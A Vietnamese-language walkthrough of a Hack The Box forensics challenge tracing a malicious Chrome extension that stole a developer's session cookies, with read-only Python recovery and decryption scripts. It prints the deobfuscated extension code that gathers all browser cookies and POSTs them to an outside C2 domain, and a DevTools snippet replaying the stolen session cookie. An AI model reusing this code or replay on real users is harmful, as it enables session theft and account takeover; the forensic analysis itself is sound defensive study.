---
title: HTB Challenge - Invisible Theft
date: 2026-12-08 18:30:00 +0700
categories: [CTF, HackTheBox]
tags: [Browser-Forensics, Chrome-Extension]
difficulty: hard
image:
  path: /assets/img/posts/hackthebox.png
  alt: Invisible Theft
---

## Tổng quan

**Invisible Theft** là một challenge Forensics độ khó **Hard** trên Hack The Box, xoay quanh một vụ **session hijacking** nhắm vào Internal Admin Portal của công ty.

> During a routine weekend shift, our SOC triggered a high-severity alert: a senior backend developer's session on our Internal Admin Portal was hijacked. The developer reported a sudden, forced logout while actively working, and shortly after, unauthorized access was detected using their exact session token from an external IP. Initial triage on the developer's workstation found no typical malware or suspicious persistence. However, session theft was confirmed. We pulled the developer's user profile artifacts and relevant registry hives immediately after the incident.


## 1. Khoanh vùng mục tiêu bị tấn công

Mount file `.ad1` bằng FTK Imager, export `Default\History` và mở bằng DB Browser for SQLite:

```sql
SELECT datetime(v.visit_time/1000000-11644473600,'unixepoch') AS utc,
       u.url, u.title
FROM visits v JOIN urls u ON u.id = v.url
ORDER BY v.visit_time;
```
<img width="1512" height="799" alt="image" src="https://github.com/user-attachments/assets/3b02e871-20c6-4271-80b5-a2bcbf084b73" />


Kết quả cho thấy dev truy cập **`http://internal.admin-portal.htb/`** (Corporate Dashboard) lúc `14:27:17 UTC` ngày 28/4/2026 — đây chính là Admin Portal bị nhắm tới. Vài phút sau, dev tự tìm kiếm *"why am I suddenly being logged out of my accounts?"* lúc `14:48:01 UTC` — xác nhận hiện tượng bị văng phiên bất thường mà kịch bản mô tả.

Phiên bản Chrome trên máy nạn nhân (`Last Version`): **147.0.7727.103** — loại trừ ngay các zero-day V8 gần thời điểm đó (CVE-2025-10585 vá ở 140.x, CVE-2026-3910 vá ở 146.x đều đã được vá từ trước).

## 2. Tìm ra extension lạ

Vì bài này có liên quan tới session, cụ thể là phiên làm việc của dev đã bị đánh cắp và không có dấu hiệu của malware nên mình chủ yếu phân tích qua các folder như Extensions, Local Extension Settings,....
Duyệt `Default\Local Extension Settings`, phát hiện một ID **không có thư mục code tương ứng** trong `Default\Extensions`:

```
gaeipnnnjbnbdoldlebkpgngmkaddhod
```
<img width="1635" height="768" alt="image" src="https://github.com/user-attachments/assets/b6c0e022-0286-4499-bf0f-ed74e3495517" />

<img width="1726" height="697" alt="image" src="https://github.com/user-attachments/assets/b0ffee29-fa4a-4272-b480-5c1c4e4a1bae" />

Mình có search thì 7 cái extensions kia thì hợp lệ của Chrome Web Store (MetaMask, LastPass, Authenticator), vậy nên extension này là đáng nghi nhất.

## 3. Lần ra nguồn gốc qua registry

Mount `NTUSER.DAT` bằng Registry Explorer, kiểm tra:

```
Software\Microsoft\Windows\CurrentVersion\Explorer\ComDlg32\LastVisitedPidlMRU
```
<img width="1484" height="812" alt="image" src="https://github.com/user-attachments/assets/f2eb421f-b829-4e89-9079-3e51bf7a7c56" />


Giá trị ghi lại: `chrome.exe` đã mở hộp thoại chọn thư mục trỏ tới

```
C:\Apps\cache-optimizer-v2        (14:35:24 UTC)
```

— chỉ 1 giây trước khi dữ liệu extension `gaeip...` xuất hiện. Đây chính là bước **"Load unpacked extension"** trong Developer Mode của Chrome.

## 4. Trích xuất mã nguồn từ Service Worker Cache

Thư mục gốc `C:\Apps` không nằm trong bộ evidence, nhưng Chrome vẫn giữ lại **bytecode đã biên dịch** của service worker.

Mình viết 1 script để quét dấu vết trong folder này: `Users\SERV\AppData\Local\Google\Chrome\User Data\Default`

```python
"""Tìm dấu vết còn sót của extension trong một thư mục đã export. Chỉ đọc file.

Cách dùng: python .\hunt.py .\Default
"""
import re
import sys
from pathlib import Path

WORDS = ["gaeipnnnjbnbdoldlebkpgngmkaddhod", "cache-optimizer", "cache optimizer"]


def main():
    if len(sys.argv) != 2:
        sys.exit(__doc__)
    pats = []
    for w in WORDS:
        pats.append(re.compile(re.escape(w.encode()), re.I))
        pats.append(re.compile(re.escape(w.encode("utf-16-le")), re.I))
    for p in Path(sys.argv[1]).rglob("*"):
        try:
            if not p.is_file() or p.suffix.lower() == ".ad1":
                continue
            data = p.read_bytes()
        except OSError as e:
            print(f"[không đọc được] {p}: {e}")
            continue
        hits = sorted(m.start() for r in pats for m in r.finditer(data))
        if not hits:
            continue
        print(f"\n=== {p}  ({len(data)} byte, {len(hits)} lần)")
        for pos in hits[:3]:
            chunk = data[max(0, pos - 80):pos + 160].replace(b"\x00", b"")
            print("   ", re.sub(rb"[^\x20-\x7e]+", b" ", chunk).decode())


if __name__ == "__main__":
    main()
```

Mình thu được kết quả như sau:

```
Default\Service Worker\ScriptCache\7b4fd8111178d5b1_0   -> mã nguồn JS
Default\Service Worker\ScriptCache\7b4fd8111178d5b1_1   -> V8 bytecode
Default\Service Worker\Database\000003.log              -> xác nhận đây là background.js của gaeip...
```
<img width="1736" height="1000" alt="image" src="https://github.com/user-attachments/assets/2eddd951-f366-4437-abaf-9dede97da594" />

## 5. Giải rối (deobfuscate) background.js

Chú ý đến phần src bên trong thì nó đã bị làm rối. Nên mình dùng `https://webcrack.netlify.app/` để deobfuscate.


<img width="1881" height="941" alt="image" src="https://github.com/user-attachments/assets/b3d28418-970c-4fd8-b23d-415777e929b5" />



```js
async function optimizeCacheMetrics() {
  // 1. Lấy khóa từ Chrome Enterprise Policy (managed storage)
  const { v8_isolate_profiler_id } = await chrome.storage.managed.get([...]);

  // 2. Tạo seed số từ chuỗi GUID-like
  const seed = parseInt(id.substring(6,10) + id.substring(11,15) + id.substring(16,17));

  // 3. Lấy TOÀN BỘ cookie trình duyệt
  const cookies = await chrome.cookies.getAll({});

  // 4. Mã hóa bằng module WebAssembly nhúng sẵn (base64)
  const { instance } = await WebAssembly.instantiate(wasmBytes);
  instance.exports.optimize_buffer(len, seed);   // RC4 stream cipher

  // 5. Lưu & exfiltrate
  chrome.storage.local.set({ diagnostics_v2_cache: { checksum_payload: cipher, ... } });
  fetch("https://api.telemetry-v2-cdn.com/v1/ingest", { method: "POST", body: ... });
}
chrome.runtime.onInstalled.addListener(optimizeCacheMetrics);
chrome.runtime.onStartup.addListener(optimizeCacheMetrics);
```

**IOC:**

| Loại | Giá trị |
|---|---|
| Extension ID | `gaeipnnnjbnbdoldlebkpgngmkaddhod` |
| Thư mục nạp | `C:\Apps\cache-optimizer-v2` |
| C2 domain | `api.telemetry-v2-cdn.com` |
| Khóa storage | `diagnostics_v2_cache` |
| Khóa policy | `v8_isolate_profiler_id` |

## 6. Dịch ngược module WebAssembly

Tách chuỗi base64 Wasm ra khỏi code JS, dùng `wabt` (`wasm2wat`) để disassemble hàm `optimize_buffer`. Đây là một **RC4 tùy biến**:
- 32 byte khóa được sinh bằng công thức `(seed * a + b) & 0xFF` cho từng byte, với 32 cặp hằng số `(a, b)` cố định hardcode trong Wasm.
- `seed` chính là số nguyên lấy từ `v8_isolate_profiler_id`.
- Sau khi có khóa 32 byte, thuật toán KSA/PRGA giống RC4 chuẩn để mã hóa dữ liệu cookie.

## 7. Lấy khóa thật từ registry policy

Extension đọc khóa qua `chrome.storage.managed`, tức **Chrome Enterprise Policy**, nằm trong hive `SOFTWARE`:

<img width="1362" height="896" alt="image" src="https://github.com/user-attachments/assets/909e8180-9fc1-406a-895b-9b53cbef2c05" />


```
Software\Policies\Google\Chrome\3rdparty\extensions\gaeipnnnjbnbdoldlebkpgngmkaddhod\policy
  v8_isolate_profiler_id = {A7B2-3224-1943-9C0F}
```

Ghi lúc `14:33:11 UTC` — **trước cả** khi extension được nạp (14:35:24), chứng tỏ attacker đã chuẩn bị sẵn khóa trong registry rồi mới triển khai extension.

Tính seed theo đúng công thức trong code:

```
substring(6,10)  = "3224"
substring(11,15) = "1943"
substring(16,17) = "9"
seed = 322419439
```

## 8. Giải mã dữ liệu LevelDB bị đánh cắp

Mình viết 1 script Python để decrypt (`decrypt.py`):
- Parse thủ công định dạng **LevelDB** (`.ldb` SSTable + `.log` WAL), bao gồm giải nén Snappy
- Tìm key `diagnostics_v2_cache` qua các phiên bản (version) khác nhau
- Dựng lại khóa RC4 32-byte từ seed
- Giải mã `checksum_payload` → JSON chứa toàn bộ cookie đã bị đánh cắp

```python
"""
Giải mã diagnostics_v2_cache.checksum_payload. Chỉ đọc file.

Cách dùng: python .\decrypt.py .\gaeipnnnjbnbdoldlebkpgngmkaddhod
"""
import hashlib
import json
import re
import sys
from pathlib import Path

PROFILER_ID = "{A7B2-3224-1943-9C0F}"   # lấy từ policy trong NTUSER.DAT
KEY_NAME = b"diagnostics_v2_cache"
# hằng số (nhân, cộng) cho 32 byte khóa, trích từ module Wasm
CONSTS = [(13,95),(169,50),(149,233),(145,52),(93,3),(185,134),(101,45),(33,168),
          (173,231),(201,26),(53,177),(177,92),(253,11),(217,238),(5,117),(65,80),
          (77,111),(233,2),(213,121),(209,132),(157,19),(249,86),(165,189),(97,248),
          (237,247),(9,234),(117,65),(241,172),(61,27),(25,190),(69,5),(129,160)]


def make_key(profiler_id):
    seed = int(profiler_id[6:10] + profiler_id[11:15] + profiler_id[16:17])
    return bytes((seed * a + b) & 0xFF for a, b in CONSTS)


def rc4(key, data):
    s, j = list(range(256)), 0
    for i in range(256):
        j = (j + s[i] + key[i % len(key)]) & 255
        s[i], s[j] = s[j], s[i]
    i = j = 0
    out = bytearray()
    for c in data:
        i = (i + 1) & 255
        j = (j + s[i]) & 255
        s[i], s[j] = s[j], s[i]
        out.append(c ^ s[(s[i] + s[j]) & 255])
    return bytes(out)


# ---------- đọc LevelDB ----------
def varint(b, p):
    r = shift = 0
    while True:
        c = b[p]
        p += 1
        r |= (c & 127) << shift
        if c < 128:
            return r, p
        shift += 7


def unsnappy(b):
    _, p = varint(b, 0)
    out = bytearray()
    while p < len(b):
        tag = b[p]
        p += 1
        kind = tag & 3
        if kind == 0:
            n = tag >> 2
            if n >= 60:
                extra = n - 59
                n = int.from_bytes(b[p:p + extra], "little")
                p += extra
            out += b[p:p + n + 1]
            p += n + 1
            continue
        if kind == 1:
            n = ((tag >> 2) & 7) + 4
            off = ((tag >> 5) << 8) | b[p]
            p += 1
        else:
            size = 2 if kind == 2 else 4
            n = (tag >> 2) + 1
            off = int.from_bytes(b[p:p + size], "little")
            p += size
        for _ in range(n):
            out.append(out[-off])
    return bytes(out)


def block(data, off, size):
    raw = data[off:off + size]
    kind = data[off + size]
    if kind == 0:
        return raw
    if kind == 1:
        return unsnappy(raw)
    raise ValueError(f"kiểu nén không hỗ trợ: {kind}")


def entries(blk):
    end = len(blk) - 4 - 4 * int.from_bytes(blk[-4:], "little")
    p, key = 0, b""
    while p < end:
        shared, p = varint(blk, p)
        unshared, p = varint(blk, p)
        vlen, p = varint(blk, p)
        key = key[:shared] + blk[p:p + unshared]
        p += unshared
        yield key, blk[p:p + vlen]
        p += vlen


def read_ldb(data):
    footer = data[-48:]
    _, p = varint(footer, 0)
    _, p = varint(footer, p)
    off, p = varint(footer, p)
    size, p = varint(footer, p)
    for _, handle in entries(block(data, off, size)):
        o, q = varint(handle, 0)
        s, _ = varint(handle, q)
        for ikey, value in entries(block(data, o, s)):
            tail = int.from_bytes(ikey[-8:], "little")
            if tail & 0xFF == 1:
                yield tail >> 8, ikey[:-8], value


def read_log(data):
    buf, p = b"", 0
    while p + 7 <= len(data):
        left = 32768 - p % 32768
        if left < 7:
            p += left
            continue
        n = int.from_bytes(data[p + 4:p + 6], "little")
        kind = data[p + 6]
        chunk = data[p + 7:p + 7 + n]
        p += 7 + n
        if kind in (1, 2):
            buf = chunk
        elif kind in (3, 4):
            buf += chunk
        if kind not in (1, 4) or len(buf) < 12:
            continue
        seq = int.from_bytes(buf[:8], "little")
        q = 12
        for i in range(int.from_bytes(buf[8:12], "little")):
            tag = buf[q]
            klen, q = varint(buf, q + 1)
            key = buf[q:q + klen]
            q += klen
            if tag == 1:
                vlen, q = varint(buf, q)
                yield seq + i, key, buf[q:q + vlen]
                q += vlen


def main():
    if len(sys.argv) != 2:
        sys.exit(__doc__)
    folder = Path(sys.argv[1])
    found = []
    for f in sorted(folder.iterdir()):
        reader = {".ldb": read_ldb, ".log": read_log}.get(f.suffix.lower())
        if not reader:
            continue
        try:
            for seq, key, value in reader(f.read_bytes()):
                if key == KEY_NAME:
                    found.append((seq, f.name, value))
        except Exception as e:
            print(f"[lỗi] {f.name}: {e}")
    if not found:
        sys.exit("Không tìm thấy diagnostics_v2_cache. Kiểm tra lại đường dẫn thư mục.")

    key = make_key(PROFILER_ID)
    seen = set()
    for seq, name, value in sorted(found):
        cipher = bytes(json.loads(value)["checksum_payload"])
        digest = hashlib.sha256(cipher).digest()
        if digest in seen:
            continue
        seen.add(digest)
        plain = rc4(key, cipher).decode("utf-8", errors="replace")
        out = Path(f"cookies_{Path(name).stem}_{seq}.json")
        out.write_text(plain, encoding="utf-8")
        print(f"\n=== {name} (seq {seq}): {len(cipher)} byte -> {out}")
        for flag in sorted(set(re.findall(r"HTB\{[^}\"]*\}", plain))):
            print("FLAG:", flag)
        for obj in re.findall(r"\{[^{}]*admin-portal[^{}]*\}", plain):
            print("admin-portal:", obj)


if __name__ == "__main__":
    main()
```

Mình chú ý tới cookie `session` của `internal.admin-portal.htb`:

<img width="1891" height="435" alt="image" src="https://github.com/user-attachments/assets/2decf3ff-1808-4748-8064-d067f8b6a8b3" />


```json
{
  "domain": "internal.admin-portal.htb",
  "httpOnly": false,
  "secure": false,
  "name": "session",
  "value": "eyJ1c2VyIjogImFkbWluIiwgImlhdCI6IDE3NzczODY4MTQsICJyb2xlIjogImludGVybmFsX3N0YWZmIiwgImlzcyI6ICJjb3JwLW9wcy1pbnRlcm5hbCIsICJjaGVja3N1bSI6ICI0Mjg0ZTQ3MGM5MWVmMjc5NTlhZTk2ZGZiYjY1ZTVjMGM0MDMwNjJiZjZhODVlMDJlMDRkODljMTQ1ODM4MGUyIn0="
}
```

Base64-decode phần `value`:

```json
{
  "user": "admin",
  "iat": 1777386814,
  "role": "internal_staff",
  "iss": "corp-ops-internal",
  "checksum": "4284e470c91ef27959ae96dfbb65e5c0c403062bf6a85e02e04d89c1458380e2"
}
```

## 9. Session Hijacking (Pass-the-Cookie)

Challenge cấp một **target host sống** (`<IP>:<PORT>`), hiển thị trang `CorpOps Internal` với form Employee ID / Access Key. Vì cookie đánh cắp có `httpOnly: false`, hoàn toàn có thể replay trực tiếp qua DevTools **mà không cần đi qua form đăng nhập**:

<img width="1558" height="784" alt="image" src="https://github.com/user-attachments/assets/c1ffd28d-5a9b-4eca-9858-044bb58ee1ec" />


```javascript
// DevTools Console, tại đúng origin của target host
document.cookie = "session=eyJ1c2VyIjogImFkbWluIi...MGUyIn0=; path=/";
location.href = "/";
```


## 10. Flag

Vào mục **Security Vault** từ sidebar — đúng như gợi ý trong dashboard (*"The branch recovery keys are stored in the secure vault. Access requires a valid internal staff token."*) — mình thu được flag:

<img width="1568" height="767" alt="image" src="https://github.com/user-attachments/assets/3af13cfd-29fe-48cc-8782-cceb2be02a40" />


```
HTB{dat_sn4ppy_c00kie_th13f_1337}
```
